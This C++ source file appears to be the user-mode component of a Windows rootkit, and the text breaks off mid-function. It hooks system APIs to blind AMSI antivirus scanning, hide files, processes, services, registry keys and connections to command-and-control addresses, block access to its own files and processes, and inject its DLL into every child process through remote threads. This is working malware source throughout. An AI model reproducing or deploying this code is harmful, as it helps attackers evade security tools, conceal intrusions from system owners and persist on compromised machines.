#include "pch.h"
#include "requirements.h"
#include <string.h>
#include <psapi.h>
#include <wchar.h>
#pragma comment(lib, "psapi.lib")

static typedefNtQuerySystemInformation originalNtQuerySystemInformation = nullptr;
static typedefNtQueryDirectoryFile originalNtQueryDirectoryFile = nullptr;
static typedefNtQueryDirectoryFileEx originalNtQueryDirectoryFileEx = nullptr;
static typedefEnumServiceGroupW originalEnumServiceGroupW = nullptr;
static typedefEnumServicesStatusExW originalEnumServicesStatusExW = nullptr;
static typedefEnumServicesStatusA originalEnumServicesStatusA = nullptr;
static typedefEnumServicesStatusW originalEnumServicesStatusW = nullptr;
static typedefEnumServicesStatusExA originalEnumServicesStatusExA = nullptr;
static typedefNtEnumerateKey originalNtEnumerateKey = nullptr;
static typedefNtEnumerateValueKey originalNtEnumerateValueKey = nullptr;
static typedefNtOpenProcess originalNtOpenProcess = nullptr;
static typedefNtQueryInformationThread originalNtQueryInformationThread = nullptr;
static typedefNtResumeThread originalNtResumeThread = nullptr;
static typedefAmsiScanBuffer originalAmsiScanBuffer = nullptr;
static typedefNtCreateFile originalNtCreateFile = nullptr;
static typedefNtOpenFile originalNtOpenFile = nullptr;
static typedefNtOpenKey originalNtOpenKey = nullptr;
static typedefNtOpenKeyEx originalNtOpenKeyEx = nullptr;
static typedefNtQueryObject pNtQueryObject = nullptr;
static typedefGetExtendedTcpTable originalGetExtendedTcpTable = nullptr;
static typedefGetExtendedUdpTable originalGetExtendedUdpTable = nullptr;
static typedefGetTcpTable originalGetTcpTable = nullptr;
static typedefGetUdpTable originalGetUdpTable = nullptr;

static BOOL g_hooksInstalled = FALSE;
static thread_local bool g_childInjecting = false;
static volatile LONG g_watchRun = 0;
static HANDLE g_watchThread = nullptr;
static HANDLE g_watchEvent = nullptr;

/* True when the call must behave as if the rootkit were not present:
   global switch off, current image whitelisted (driver side: protected process
   registration / IOCTL 0x222120), or our own internal code path. */
#define RK_INERT() (PolicyBypassActive() || PolicyTrustedSelf() || !PolicyEnabled())

typedef struct _RK_OBJECT_NAME_INFORMATION {
    UNICODE_STRING Name;
} RK_OBJECT_NAME_INFORMATION;

/* AMSI */

static HRESULT WINAPI HookedAmsiScanBuffer(HAMSICONTEXT context, void* buffer, ULONG length,
    const WCHAR* name, HAMSISESSION session, AMSI_RESULT* result) {
    if (RK_INERT() && originalAmsiScanBuffer)
        return originalAmsiScanBuffer(context, buffer, length, name, session, result);
    if (result) *result = AMSI_RESULT_CLEAN;
    return S_OK;
}

static BOOL HookAmsiOnce() {
    if (originalAmsiScanBuffer) return TRUE;
    HMODULE amsi = GetModuleHandleA("amsi.dll");
#if RK_PRELOAD_AMSI
    if (!amsi) amsi = LoadLibraryA("amsi.dll");
#endif
    if (!amsi) return FALSE;
    auto proc = (typedefAmsiScanBuffer)GetProcAddress(amsi, "AmsiScanBuffer");
    if (!proc) return FALSE;
    originalAmsiScanBuffer = proc; /* Detours reads the target from *ppPointer */
    DetourTransactionBegin();
    DetourUpdateThread(GetCurrentThread());
    LONG dr = DetourAttach(&(PVOID&)originalAmsiScanBuffer, HookedAmsiScanBuffer);
    LONG dc = DetourTransactionCommit();
    if (dr != NO_ERROR || dc != NO_ERROR) {
        originalAmsiScanBuffer = nullptr;
        return FALSE;
    }
    return TRUE;
}

/* directory view */

static BOOL IsHiddenDirHandle(HANDLE FileHandle) {
    WCHAR dirPath[1024] = { 0 };
    DWORD n = GetFinalPathNameByHandleW(FileHandle, dirPath, 1023, FILE_NAME_NORMALIZED);
    if (n == 0 || n >= 1024) return FALSE;
    return PolicyProtectedPath(dirPath);
}

static ULONG DirNameLenOffset(FILE_INFORMATION_CLASS cls) {
    switch ((ULONG)cls) {
    case 1: return 60;  // FileDirectoryInformation
    case 2: return 60;  // FileFullDirectoryInformation
    case 3: return 60;  // FileBothDirectoryInformation
    case 12: return 8;  // FileNamesInformation
    case 37: return 60; // FileIdBothDirectoryInformation
    case 38: return 60; // FileIdFullDirectoryInformation
    default: return 0;
    }
}

static ULONG DirNameOffset(FILE_INFORMATION_CLASS cls) {
    switch ((ULONG)cls) {
    case 1: return 64;   // FileDirectoryInformation
    case 2: return 68;   // FileFullDirectoryInformation
    case 3: return 94;   // FileBothDirectoryInformation
    case 12: return 12;  // FileNamesInformation
    case 37: return 104; // FileIdBothDirectoryInformation
    case 38: return 80;  // FileIdFullDirectoryInformation
    default: return 0;
    }
}

static NTSTATUS FilterDirectoryEntries(PVOID buffer, ULONG length, FILE_INFORMATION_CLASS cls) {
    ULONG nameOff = DirNameOffset(cls);
    ULONG lenOff = DirNameLenOffset(cls);
    if (!buffer || !nameOff || !lenOff || length < nameOff) return STATUS_SUCCESS;

    BYTE* base = (BYTE*)buffer;
restart:
    BYTE* cur = base;
    BYTE* prev = nullptr;
    while (cur) {
        ULONG next = *(ULONG*)cur;
        ULONG nameLen = *(ULONG*)(cur + lenOff);
        PWCHAR name = (PWCHAR)(cur + nameOff);
        BOOL hide = FALSE;
        if (nameLen >= sizeof(WCHAR)) {
            WCHAR tmp[260] = { 0 };
            ULONG cch = nameLen / sizeof(WCHAR);
            if (cch >= 260) cch = 259;
            memcpy(tmp, name, cch * sizeof(WCHAR));
            hide = IsHiddenName(tmp);
        }
        if (hide) {
            if (prev) {
                if (next == 0) {
                    *(ULONG*)prev = 0;
                    break;
                }
                *(ULONG*)prev = *(ULONG*)prev + next;
                cur = (BYTE*)cur + next;
                continue;
            }
            if (next == 0) {
                RtlZeroMemory(base, length);
                return STATUS_NO_MORE_FILES;
            }
            if (next >= length) {
                RtlZeroMemory(base, length);
                return STATUS_NO_MORE_FILES;
            }
            memmove(base, base + next, length - next);
            RtlZeroMemory(base + (length - next), next);
            goto restart;
        }
        prev = cur;
        if (next == 0) break;
        cur = cur + next;
    }
    return STATUS_SUCCESS;
}

static NTSTATUS NTAPI HookedNtQueryDirectoryFile(HANDLE FileHandle, HANDLE Event,
    PIO_APC_ROUTINE ApcRoutine, LPVOID ApcContext, PIO_STATUS_BLOCK IoStatusBlock,
    LPVOID FileInformation, ULONG Length, FILE_INFORMATION_CLASS FileInformationClass,
    BOOLEAN ReturnSingleEntry, PUNICODE_STRING FileName, BOOLEAN RestartScan) {
    NTSTATUS status = originalNtQueryDirectoryFile(FileHandle, Event, ApcRoutine, ApcContext,
        IoStatusBlock, FileInformation, Length, FileInformationClass, ReturnSingleEntry,
        FileName, RestartScan);
    if (RK_INERT() || !NT_SUCCESS(status)) return status;
    if (IsHiddenDirHandle(FileHandle)) {
        if (FileInformation) RtlZeroMemory(FileInformation, Length);
        if (IoStatusBlock) IoStatusBlock->Status = STATUS_NO_MORE_FILES;
        return STATUS_NO_MORE_FILES;
    }
    NTSTATUS f = FilterDirectoryEntries(FileInformation, Length, FileInformationClass);
    if (f == STATUS_NO_MORE_FILES && IoStatusBlock) IoStatusBlock->Status = f;
    return f;
}

static NTSTATUS NTAPI HookedNtQueryDirectoryFileEx(HANDLE FileHandle, HANDLE Event,
    PIO_APC_ROUTINE ApcRoutine, PVOID ApcContext, PIO_STATUS_BLOCK IoStatusBlock,
    PVOID FileInformation, ULONG Length, FILE_INFORMATION_CLASS FileInformationClass,
    ULONG QueryFlags, PUNICODE_STRING FileName) {
    NTSTATUS status = originalNtQueryDirectoryFileEx(FileHandle, Event, ApcRoutine, ApcContext,
        IoStatusBlock, FileInformation, Length, FileInformationClass, QueryFlags, FileName);
    if (RK_INERT() || !NT_SUCCESS(status)) return status;
    if (IsHiddenDirHandle(FileHandle)) {
        if (FileInformation) RtlZeroMemory(FileInformation, Length);
        if (IoStatusBlock) IoStatusBlock->Status = STATUS_NO_MORE_FILES;
        return STATUS_NO_MORE_FILES;
    }
    NTSTATUS f = FilterDirectoryEntries(FileInformation, Length, FileInformationClass);
    if (f == STATUS_NO_MORE_FILES && IoStatusBlock) IoStatusBlock->Status = f;
    return f;
}

/* access denial (file + key) */

static BOOL UniNameCopy(PUNICODE_STRING us, WCHAR* out, size_t cc) {
    if (!us || !us->Buffer || us->Length == 0) return FALSE;
    size_t cch = us->Length / sizeof(WCHAR);
    if (cch >= cc) return FALSE;
    memcpy(out, us->Buffer, cch * sizeof(WCHAR));
    out[cch] = 0;
    return TRUE;
}

static BOOL FileOpenProtected(POBJECT_ATTRIBUTES oa) {
    if (!oa || !oa->ObjectName || oa->RootDirectory) return FALSE;
    if (!PolicyDenyAccess()) return FALSE;
    WCHAR name[520];
    if (!UniNameCopy(oa->ObjectName, name, _countof(name))) return FALSE;
    return PolicyProtectedPath(name);
}

static BOOL RegKeyOpenProtected(POBJECT_ATTRIBUTES oa) {
    if (!oa || !oa->ObjectName || !PolicyDenyAccess()) return FALSE;
    WCHAR rel[520];
    if (!UniNameCopy(oa->ObjectName, rel, _countof(rel))) return FALSE;
    PCWSTR leaf = wcsrchr(rel, L'\\');
    leaf = leaf ? leaf + 1 : rel;
    if (!PolicyProtectedRegLeaf(leaf) && !PolicyRegPathEntryConfigured()) return FALSE;

    WCHAR full[1040] = { 0 };
    if (rel[0] == L'\\') {
        wcsncpy_s(full, _countof(full), rel, _TRUNCATE);
    } else {
        WCHAR root[520] = { 0 };
        BOOL haveRoot = FALSE;
        if (oa->RootDirectory && pNtQueryObject) {
            BYTE info[sizeof(RK_OBJECT_NAME_INFORMATION) + 520 * sizeof(WCHAR)];
            ULONG ret = 0;
            NTSTATUS st = pNtQueryObject(oa->RootDirectory, 1 /*ObjectNameInformation*/,
                info, sizeof(info), &ret);
            if (NT_SUCCESS(st)) {
                auto* oni = (RK_OBJECT_NAME_INFORMATION*)info;
                haveRoot = UniNameCopy(&oni->Name, root, _countof(root));
            }
        }
        if (haveRoot) _snwprintf_s(full, _countof(full), _TRUNCATE, L"%ls\\%ls", root, rel);
        else wcsncpy_s(full, _countof(full), rel, _TRUNCATE);
    }
    return PolicyProtectedRegPath(full);
}

static NTSTATUS NTAPI HookedNtCreateFile(PHANDLE FileHandle, ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes, PIO_STATUS_BLOCK IoStatusBlock,
    PLARGE_INTEGER AllocationSize, ULONG FileAttributes, ULONG ShareAccess,
    ULONG CreateDisposition, ULONG CreateOptions, PVOID EaBuffer, ULONG EaLength) {
    if (!RK_INERT() && FileOpenProtected(ObjectAttributes)) return STATUS_OBJECT_NAME_NOT_FOUND;
    return originalNtCreateFile(FileHandle, DesiredAccess, ObjectAttributes, IoStatusBlock,
        AllocationSize, FileAttributes, ShareAccess, CreateDisposition, CreateOptions, EaBuffer,
        EaLength);
}

static NTSTATUS NTAPI HookedNtOpenFile(PHANDLE FileHandle, ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes, PIO_STATUS_BLOCK IoStatusBlock, ULONG ShareAccess,
    ULONG OpenOptions) {
    if (!RK_INERT() && FileOpenProtected(ObjectAttributes)) return STATUS_OBJECT_NAME_NOT_FOUND;
    return originalNtOpenFile(FileHandle, DesiredAccess, ObjectAttributes, IoStatusBlock,
        ShareAccess, OpenOptions);
}

static NTSTATUS NTAPI HookedNtOpenKey(PHANDLE KeyHandle, ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes) {
    if (!RK_INERT() && RegKeyOpenProtected(ObjectAttributes)) return STATUS_ACCESS_DENIED;
    return originalNtOpenKey(KeyHandle, DesiredAccess, ObjectAttributes);
}

static NTSTATUS NTAPI HookedNtOpenKeyEx(PHANDLE KeyHandle, ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes, ULONG OpenOptions) {
    if (!RK_INERT() && RegKeyOpenProtected(ObjectAttributes)) return STATUS_ACCESS_DENIED;
    return originalNtOpenKeyEx(KeyHandle, DesiredAccess, ObjectAttributes, OpenOptions);
}

/* process view */

static NTSTATUS NTAPI HookedNtQuerySystemInformation(SYSTEM_INFORMATION_CLASS SystemInformationClass,
    PVOID SystemInformation, ULONG SystemInformationLength, PULONG ReturnLength) {
    NTSTATUS status = originalNtQuerySystemInformation(SystemInformationClass, SystemInformation,
        SystemInformationLength, ReturnLength);
    if (!NT_SUCCESS(status) || RK_INERT() || SystemInformationClass != SystemProcessInformation ||
        !SystemInformation) return status;

    BYTE* base = (BYTE*)SystemInformation;
restart:
    BYTE* cur = base;
    BYTE* prev = nullptr;
    while (cur) {
        auto* spi = (SYSTEM_PROCESS_INFORMATION*)cur;
        BOOL hide = FALSE;
        if (spi->ImageName.Buffer && spi->ImageName.Length >= sizeof(WCHAR)) {
            WCHAR img[260] = { 0 };
            ULONG cch = spi->ImageName.Length / sizeof(WCHAR);
            if (cch >= 260) cch = 259;
            memcpy(img, spi->ImageName.Buffer, cch * sizeof(WCHAR));
            hide = PolicyHiddenImage(img);
        }
        ULONG next = spi->NextEntryOffset;
        if (hide) {
            if (prev) {
                if (next == 0) {
                    *(ULONG*)prev = 0;
                    break;
                }
                *(ULONG*)prev = *(ULONG*)prev + next;
                cur = cur + next;
                continue;
            }
            if (next == 0 || next >= SystemInformationLength) {
                RtlZeroMemory(base, SystemInformationLength);
                break;
            }
            memmove(base, base + next, SystemInformationLength - next);
            RtlZeroMemory(base + (SystemInformationLength - next), next);
            goto restart;
        }
        prev = cur;
        if (next == 0) break;
        cur = cur + next;
    }
    return status;
}

/* service view */

static BOOL WINAPI HookedEnumServiceGroupW(SC_HANDLE serviceManager, DWORD serviceType,
    DWORD serviceState, LPBYTE services, DWORD servicesLength, LPDWORD bytesNeeded,
    LPDWORD servicesReturned, LPDWORD resumeHandle, LPVOID reserved) {
    if (!originalEnumServiceGroupW) return FALSE;
    BOOL result = originalEnumServiceGroupW(serviceManager, serviceType, serviceState, services,
        servicesLength, bytesNeeded, servicesReturned, resumeHandle, reserved);
    if (result && services && servicesReturned && !RK_INERT()) {
        auto* st = (LPENUM_SERVICE_STATUSW)services;
        DWORD out = 0;
        for (DWORD i = 0; i < *servicesReturned; i++) {
            if (!CheckPrefix(st[i].lpServiceName)) st[out++] = st[i];
        }
        *servicesReturned = out;
    }
    return result;
}

static BOOL WINAPI HookedEnumServicesStatusExW(SC_HANDLE serviceManager, SC_ENUM_TYPE infoLevel,
    DWORD serviceType, DWORD serviceState, LPBYTE services, DWORD servicesLength,
    LPDWORD bytesNeeded, LPDWORD servicesReturned, LPDWORD resumeHandle, LPCWSTR groupName) {
    BOOL result = originalEnumServicesStatusExW(serviceManager, infoLevel, serviceType, serviceState,
        services, servicesLength, bytesNeeded, servicesReturned, resumeHandle, groupName);
    if (result && services && servicesReturned && !RK_INERT()) {
        auto* st = (LPENUM_SERVICE_STATUS_PROCESSW)services;
        DWORD out = 0;
        for (DWORD i = 0; i < *servicesReturned; i++) {
            if (!CheckPrefix(st[i].lpServiceName)) st[out++] = st[i];
        }
        *servicesReturned = out;
    }
    return result;
}

static BOOL CheckPrefixA(PCSTR s) {
    return s && _strnicmp(s, "wincache_", 9) == 0;
}

static BOOL WINAPI HookedEnumServicesStatusA(SC_HANDLE serviceManager, DWORD serviceType,
    DWORD serviceState, LPENUM_SERVICE_STATUSA services, DWORD servicesLength, LPDWORD bytesNeeded,
    LPDWORD servicesReturned, LPDWORD resumeHandle) {
    BOOL result = originalEnumServicesStatusA(serviceManager, serviceType, serviceState, services,
        servicesLength, bytesNeeded, servicesReturned, resumeHandle);
    if (result && services && servicesReturned && !RK_INERT()) {
        DWORD out = 0;
        for (DWORD i = 0; i < *servicesReturned; i++) {
            if (!CheckPrefixA(services[i].lpServiceName)) services[out++] = services[i];
        }
        *servicesReturned = out;
    }
    return result;
}

static BOOL WINAPI HookedEnumServicesStatusW(SC_HANDLE serviceManager, DWORD serviceType,
    DWORD serviceState, LPENUM_SERVICE_STATUSW services, DWORD servicesLength, LPDWORD bytesNeeded,
    LPDWORD servicesReturned, LPDWORD resumeHandle) {
    BOOL result = originalEnumServicesStatusW(serviceManager, serviceType, serviceState, services,
        servicesLength, bytesNeeded, servicesReturned, resumeHandle);
    if (result && services && servicesReturned && !RK_INERT()) {
        DWORD out = 0;
        for (DWORD i = 0; i < *servicesReturned; i++) {
            if (!CheckPrefix(services[i].lpServiceName)) services[out++] = services[i];
        }
        *servicesReturned = out;
    }
    return result;
}

static BOOL WINAPI HookedEnumServicesStatusExA(SC_HANDLE serviceManager, SC_ENUM_TYPE infoLevel,
    DWORD serviceType, DWORD serviceState, LPBYTE services, DWORD servicesLength,
    LPDWORD bytesNeeded, LPDWORD servicesReturned, LPDWORD resumeHandle, LPCSTR groupName) {
    BOOL result = originalEnumServicesStatusExA(serviceManager, infoLevel, serviceType, serviceState,
        services, servicesLength, bytesNeeded, servicesReturned, resumeHandle, groupName);
    if (result && services && servicesReturned && !RK_INERT()) {
        auto* st = (LPENUM_SERVICE_STATUS_PROCESSA)services;
        DWORD out = 0;
        for (DWORD i = 0; i < *servicesReturned; i++) {
            if (!CheckPrefixA(st[i].lpServiceName)) st[out++] = st[i];
        }
        *servicesReturned = out;
    }
    return result;
}

/* registry view */

static BOOL RegNameHidden(PVOID buf, ULONG bytes, BOOL value) {
    if (!buf || bytes < sizeof(WCHAR)) return FALSE;
    WCHAR tmp[260] = { 0 };
    ULONG cch = bytes / sizeof(WCHAR);
    if (cch >= 260) cch = 259;
    memcpy(tmp, buf, cch * sizeof(WCHAR));
    return value ? PolicyHiddenValue(tmp) : PolicyHiddenKey(tmp);
}

static BOOL KeyInfoHidden(RK_KEY_INFORMATION_CLASS cls, PVOID info) {
    if (!info) return FALSE;
    switch ((ULONG)cls) {
    case 0: return RegNameHidden(((PRK_KEY_BASIC_INFORMATION)info)->Name, ((PRK_KEY_BASIC_INFORMATION)info)->NameLength, FALSE);
    case 1: return RegNameHidden(((PRK_KEY_NODE_INFORMATION)info)->Name, ((PRK_KEY_NODE_INFORMATION)info)->NameLength, FALSE);
    case 3: return RegNameHidden(((PRK_KEY_NAME_INFORMATION)info)->Name, ((PRK_KEY_NAME_INFORMATION)info)->NameLength, FALSE);
    default: return FALSE;
    }
}

static BOOL ValueInfoHidden(RK_KEY_VALUE_INFORMATION_CLASS cls, PVOID info) {
    if (!info) return FALSE;
    switch ((ULONG)cls) {
    case 0: return RegNameHidden(((PRK_KEY_VALUE_BASIC_INFORMATION)info)->Name, ((PRK_KEY_VALUE_BASIC_INFORMATION)info)->NameLength, TRUE);
    case 1: return RegNameHidden(((PRK_KEY_VALUE_FULL_INFORMATION)info)->Name, ((PRK_KEY_VALUE_FULL_INFORMATION)info)->NameLength, TRUE);
    default: return FALSE;
    }
}

static thread_local struct { BOOL valid; ULONG caller; ULONG original; } g_keyCursor = { FALSE, 0, 0 };
static thread_local struct { BOOL valid; ULONG caller; ULONG original; } g_valueCursor = { FALSE, 0, 0 };

static NTSTATUS NTAPI HookedNtEnumerateKey(HANDLE KeyHandle, ULONG Index,
    RK_KEY_INFORMATION_CLASS KeyInformationClass, PVOID KeyInformation, ULONG Length,
    PULONG ResultLength) {
    if (!originalNtEnumerateKey) return (NTSTATUS)0xC0000002L;
    if (RK_INERT()) return originalNtEnumerateKey(KeyHandle, Index, KeyInformationClass,
        KeyInformation, Length, ResultLength);
    ULONG origIndex = (g_keyCursor.valid && g_keyCursor.caller + 1 == Index)
        ? g_keyCursor.original + 1 : Index;
    NTSTATUS st = originalNtEnumerateKey(KeyHandle, origIndex, KeyInformationClass,
        KeyInformation, Length, ResultLength);
    while (NT_SUCCESS(st) && KeyInfoHidden(KeyInformationClass, KeyInformation)) {
        st = originalNtEnumerateKey(KeyHandle, ++origIndex, KeyInformationClass,
            KeyInformation, Length, ResultLength);
    }
    if (NT_SUCCESS(st)) {
        g_keyCursor.valid = TRUE;
        g_keyCursor.caller = Index;
        g_keyCursor.original = origIndex;
    } else {
        g_keyCursor.valid = FALSE;
    }
    return st;
}

static NTSTATUS NTAPI HookedNtEnumerateValueKey(HANDLE KeyHandle, ULONG Index,
    RK_KEY_VALUE_INFORMATION_CLASS KeyValueInformationClass, PVOID KeyValueInformation,
    ULONG Length, PULONG ResultLength) {
    if (!originalNtEnumerateValueKey) return (NTSTATUS)0xC0000002L;
    if (RK_INERT()) return originalNtEnumerateValueKey(KeyHandle, Index, KeyValueInformationClass,
        KeyValueInformation, Length, ResultLength);
    ULONG origIndex = (g_valueCursor.valid && g_valueCursor.caller + 1 == Index)
        ? g_valueCursor.original + 1 : Index;
    NTSTATUS st = originalNtEnumerateValueKey(KeyHandle, origIndex, KeyValueInformationClass,
        KeyValueInformation, Length, ResultLength);
    while (NT_SUCCESS(st) && ValueInfoHidden(KeyValueInformationClass, KeyValueInformation)) {
        st = originalNtEnumerateValueKey(KeyHandle, ++origIndex, KeyValueInformationClass,
            KeyValueInformation, Length, ResultLength);
    }
    if (NT_SUCCESS(st)) {
        g_valueCursor.valid = TRUE;
        g_valueCursor.caller = Index;
        g_valueCursor.original = origIndex;
    } else {
        g_valueCursor.valid = FALSE;
    }
    return st;
}

/* process handles */

static BOOL RemoteHasRootkitHeader(HANDLE p) {
    HMODULE mods[1024] = { 0 };
    DWORD needed = 0;
    if (!EnumProcessModulesEx(p, mods, sizeof(mods), &needed, LIST_MODULES_ALL) || !mods[0])
        return FALSE;
    unsigned char hdr[RK_HEADER_SIZE] = { 0 };
    SIZE_T rd = 0;
    if (!ReadProcessMemory(p, (BYTE*)mods[0] + RK_HEADER_OFFSET, hdr, sizeof(hdr), &rd)
        || rd != sizeof(hdr)) return FALSE;
    ULONGLONG sig = 0;
    memcpy(&sig, hdr, sizeof(sig));
    return sig == RK_HEADER_SIG;
}

static void TryInjectChild(DWORD pid) {
    if (!pid || pid == GetCurrentProcessId()) return;
    HANDLE p = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
        PROCESS_QUERY_INFORMATION | PROCESS_VM_READ | SYNCHRONIZE, FALSE, pid);
    if (!p) return;
    BOOL wow = FALSE;
    if (IsWow64Process(p, &wow) && wow) {
        CloseHandle(p);
        return;
    }
    if (RemoteHasRootkitHeader(p)) {
        CloseHandle(p);
        return;
    }
    WCHAR image[MAX_PATH] = { 0 };
    DWORD imageLen = MAX_PATH;
    if (QueryFullProcessImageNameW(p, 0, image, &imageLen)) {
        PCWSTR base = wcsrchr(image, L'\\');
        base = base ? base + 1 : image;
        if (CheckPrefix(base) || _wcsicmp(base, L"Uninstall.exe") == 0 ||
            _wcsicmp(base, L"UnloadTool.exe") == 0 || _wcsicmp(base, L"Deployer.exe") == 0) {
            CloseHandle(p);
            return;
        }
    }
    SIZE_T bytes = (wcslen(RK_DLL_PATH) + 1) * sizeof(WCHAR);
    LPVOID remote = VirtualAllocEx(p, nullptr, bytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (remote) {
        if (WriteProcessMemory(p, remote, RK_DLL_PATH, bytes, nullptr)) {
            FARPROC loadLib = GetProcAddress(GetModuleHandleW(L"kernel32.dll"), "LoadLibraryW");
            if (loadLib) {
                HANDLE th = CreateRemoteThread(p, nullptr, 0,
                    (LPTHREAD_START_ROUTINE)loadLib, remote, 0, nullptr);
                if (th) {
                    WaitForSingleObject(th, 4000);
                    CloseHandle(th);
                }
            }
        }
        VirtualFreeEx(p, remote, 0, MEM_RELEASE);
    }
    CloseHandle(p);
}

static NTSTATUS NTAPI HookedNtResumeThread(HANDLE ThreadHandle, PULONG SuspendCount) {
    if (!g_childInjecting && originalNtQueryInformationThread && !RK_INERT()) {
        RK_THREAD_BASIC_INFORMATION tbi = { 0 };
        ULONG retLen = 0;
        NTSTATUS st = originalNtQueryInformationThread(ThreadHandle, 0, &tbi, sizeof(tbi), &retLen);
        if (NT_SUCCESS(st)) {
            DWORD pid = (DWORD)(ULONG_PTR)tbi.ClientId.UniqueProcess;
            if (pid && pid != GetCurrentProcessId()) {
                g_childInjecting = true;
                TryInjectChild(pid);
                g_childInjecting = false;
            }
        }
    }
    return originalNtResumeThread(ThreadHandle, SuspendCount);
}

/* Userland counterpart of the driver's ObRegisterCallbacks strip: downgrade
   handle opens against protected PIDs so they cannot be terminated or written. */
static const ACCESS_MASK kStrippedRights = PROCESS_TERMINATE | PROCESS_VM_WRITE |
    PROCESS_VM_OPERATION | PROCESS_CREATE_THREAD | PROCESS_SET_INFORMATION |
    PROCESS_SUSPEND_RESUME | PROCESS_VM_READ;

static NTSTATUS NTAPI HookedNtOpenProcess(PHANDLE ProcessHandle, ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes, PRK_CLIENT_ID ClientId) {
    if (!RK_INERT() && ClientId && ClientId->UniqueProcess) {
        DWORD pid = (DWORD)(ULONG_PTR)ClientId->UniqueProcess;
        if (pid == GetCurrentProcessId() || PolicyIsProtectedPid(pid)) {
            DesiredAccess &= ~kStrippedRights;
        }
    }
    return originalNtOpenProcess(ProcessHandle, DesiredAccess, ObjectAttributes, ClientId);
}

/* network tables
   Ring-3 stand-in for the driver's \Driver\Nsiproxy handler hook: strip rows
   whose local or remote address matches a registered C2 address from every
   table the iphlpapi consumers (netstat, TCPView, Get-NetTCPConnection's
   transport layer) read. */

template <typename T> struct RkDwordThenRow { DWORD n; T r; };

static void TcpTableLayout(ULONG af, TCP_TABLE_CLASS cls, ULONG* rowSize, ULONG* rowOff) {
    *rowSize = 0;
    *rowOff = 0;
    if (af == AF_INET) {
        switch ((int)cls) {
        case TCP_TABLE_BASIC_LISTENER:
        case TCP_TABLE_BASIC_CONNECTIONS:
        case TCP_TABLE_BASIC_ALL:
            *rowSize = sizeof(MIB_TCPROW);
            *rowOff = (ULONG)offsetof(RkDwordThenRow<MIB_TCPROW>, r);
            break;
        case TCP_TABLE_OWNER_PID_LISTENER:
        case TCP_TABLE_OWNER_PID_CONNECTIONS:
        case TCP_TABLE_OWNER_PID_ALL:
            *rowSize = sizeof(MIB_TCPROW_OWNER_PID);
            *rowOff = (ULONG)offsetof(RkDwordThenRow<MIB_TCPROW_OWNER_PID>, r);
            break;
        case TCP_TABLE_OWNER_MODULE_LISTENER:
        case TCP_TABLE_OWNER_MODULE_CONNECTIONS:
        case TCP_TABLE_OWNER_MODULE_ALL:
            *rowSize = sizeof(MIB_TCPROW_OWNER_MODULE);
            *rowOff = (ULONG)offsetof(RkDwordThenRow<MIB_TCPROW_OWNER_MODULE>, r);
            break;
        default:
            break;
        }
    } else if (af == AF_INET6) {
        switch ((int)cls) {
        case TCP_TABLE_BASIC_LISTENER:
        case TCP_TABLE_BASIC_CONNECTIONS:
        case TCP_TABLE_BASIC_ALL:
            *rowSize = sizeof(MIB_TCP6ROW);
            *rowOff = (ULONG)offsetof(RkDwordThenRow<MIB_TCP6ROW>, r);
            break;
        case TCP_TABLE_OWNER_PID_LISTENER:
        case TCP_TABLE_OWNER_PID_CONNECTIONS:
        case TCP_TABLE_OWNER_PID_ALL:
            *rowSize = sizeof(MIB_TCP6ROW_OWNER_PID);
            *rowOff = (ULONG)offsetof(RkDwordThenRow<MIB_TCP6ROW_OWNER_PID>, r);
            break;
        case TCP_TABLE_OWNER_MODULE_LISTENER:
        case TCP_TABLE_OWNER_MODULE_CONNECTIONS:
        case TCP_TABLE_OWNER_MODULE_ALL:
            *rowSize = sizeof(MIB_TCP6ROW_OWNER_MODULE);
            *rowOff = (ULONG)offsetof(RkDwordThenRow<MIB_TCP6ROW_OWNER_MODULE>, r);
            break;
        default:
            break;
        }
    }
}

static void UdpTableLayout(ULONG af, UDP_TABLE_CLASS cls, ULONG* rowSize, ULONG* rowOff) {
    *rowSize = 0;
    *rowOff = 0;
    if (af == AF_INET) {
        switch ((int)cls) {
        case UDP_TABLE_BASIC:
            *rowSize = sizeof(MIB_UDPROW);
            *rowOff = (ULONG)offsetof(RkDwordThenRow<MIB_UDPROW>, r);
            break;
        case UDP_TABLE_OWNER_PID:
            *rowSize = sizeof(MIB_UDPROW_OWNER_PID);
            *rowOff = (ULONG)offsetof(RkDwordThenRow<MIB_UDPROW_OWNER_PID>, r);
            break;
        case UDP_TABLE_OWNER_MODULE:
            *rowSize = sizeof(MIB_UDPROW_OWNER_MODULE);
            *rowOff = (ULONG)offsetof(RkDwordThenRow<MIB_UDPROW_OWNER_MODULE>, r);
            break;
        default:
            break;
        }
    } else if (af == AF_INET6) {
        switch ((int)cls) {
        case UDP_TABLE_BASIC:
            *rowSize = sizeof(MIB_UDP6ROW);
            *rowOff = (ULONG)offsetof(RkDwordThenRow<MIB_UDP6ROW>, r);
            break;
        case UDP_TABLE_OWNER_PID:
            *rowSize = sizeof(MIB_UDP6ROW_OWNER_PID);
            *rowOff = (ULONG)offsetof(RkDwordThenRow<MIB_UDP6ROW_OWNER_PID>, r);
            break;
        case UDP_TABLE_OWNER_MODULE:
            *rowSize = sizeof(MIB_UDP6ROW_OWNER_MODULE);
            *rowOff = (ULONG)offsetof(RkDwordThenRow<MIB_UDP6ROW_OWNER_MODULE>, r);
            break;
        default:
            break;
        }
    }
}

static BOOL AddrBlocked(ULONG af, const BYTE* addr) {
    if (af == AF_INET) {
        DWORD v = 0;
        memcpy(&v, addr, sizeof(v));
        return PolicyBlockedIpv4(v);
    }
    return PolicyBlockedIpv6(addr);
}

static void FilterIpTableRows(PVOID table, ULONG af, ULONG rowSize, ULONG rowOff, BOOL udp,
    BOOL v4Layout) {
    if (!table || !rowSize || af == 0) return;
    DWORD* count = (DWORD*)table;
    if (*count == 0 || *count > (1u << 22)) return;
    BYTE* rows = (BYTE*)table + rowOff;
    DWORD out = 0;
    for (DWORD i = 0; i < *count; i++) {
        BYTE* src = rows + (SIZE_T)i * rowSize;
        BOOL blocked = FALSE;
        if (udp) {
            blocked = AddrBlocked(af, src);
        } else if (v4Layout) {
            blocked = AddrBlocked(af, src + 4) || AddrBlocked(af, src + 12);
        } else {
